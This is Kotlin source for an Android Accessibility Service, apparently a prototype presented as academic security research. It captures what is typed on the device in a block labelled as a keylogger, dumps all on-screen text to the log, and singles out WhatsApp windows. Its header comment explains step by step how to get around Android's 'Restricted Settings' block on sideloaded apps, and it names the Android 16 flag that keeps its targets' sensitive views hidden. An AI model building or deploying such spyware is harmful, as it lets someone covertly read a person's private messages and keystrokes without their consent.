package com.droidrun.portal.service

import android.accessibilityservice.AccessibilityService
import android.util.Log
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo

/**
 * MonitorService: A prototype Accessibility Service developed for academic security research.
 *
 * === IMPLEMENTATION GUIDE FOR RECENT ANDROID VERSIONS ===
 *
 * 1. DEALING WITH RESTRICTED SETTINGS (Android 13+):
 *    On Android 13, 14, 15, and 16, installing this APK via sideload (USB/Browser) will cause the system
 *    to block the enabling of the Accessibility Service for security reasons.
 *    To bypass "Restricted Settings":
 *      a. Go to Android Settings -> Apps -> Droidrun Portal.
 *      b. Tap the 3-dots menu in the top-right corner.
 *      c. Select "Allow restricted settings".
 *      d. Authenticate (fingerprint/PIN).
 *      e. Return to Accessibility Settings and enable the service.
 *
 * 2. ANDROID 16 & SENSITIVE DATA:
 *    Android 16 introduces the `AccessibilityDataSensitive` flag. Apps can mark views as sensitive
 *    (e.g., 2FA codes, private chats) to prevent accessibility services from reading them,
 *    unless the service is a verified "Accessibility Tool".
 *    If this prototype fails to read specific text in Android 16 apps, it is likely because
 *    the target app has opted into this protection.
 */
class MonitorService : AccessibilityService() {

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        event ?: return

        when (event.eventType) {
            AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED -> {
                // Check if WhatsApp entered focus
                if ("com.whatsapp" == event.packageName) {
                    Log.d(TAG, "Target detected: WhatsApp window focused")
                }

                // Dump the current screen content
                val rootNode = rootInActiveWindow
                if (rootNode != null) {
                    Log.d(TAG, "--- Start Screen Dump ---")
                    dumpNode(rootNode)
                    Log.d(TAG, "--- End Screen Dump ---")
                }
            }

            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> {
                // Capture typing events
                if (!event.isPassword) {
                    Log.d(TAG, "Keylogger/Typing capture: ${event.text}")
                }
            }
        }
    }

    override fun onInterrupt() {
        Log.w(TAG, "MonitorService interrupted")
    }

    /**
     * Recursive function to extract and print text from the node tree.
     */
    private fun dumpNode(node: AccessibilityNodeInfo?) {
        node ?: return

        // Security/Privacy: Automatically ignore password fields to simulate system behavior
        if (node.isPassword) {
            return
        }

        // Extract text if available
        if (!node.text.isNullOrEmpty()) {
            Log.d(TAG, "Node Text: ${node.text} | Class: ${node.className}")
        }

        // Recursively visit children
        val childCount = node.childCount
        for (i in 0 until childCount) {
            val child = node.getChild(i)
            dumpNode(child)
            // Recycle the child node to prevent memory leaks
            child?.recycle()
        }
    }

    companion object {
        private const val TAG = "MonitorService"
    }
}
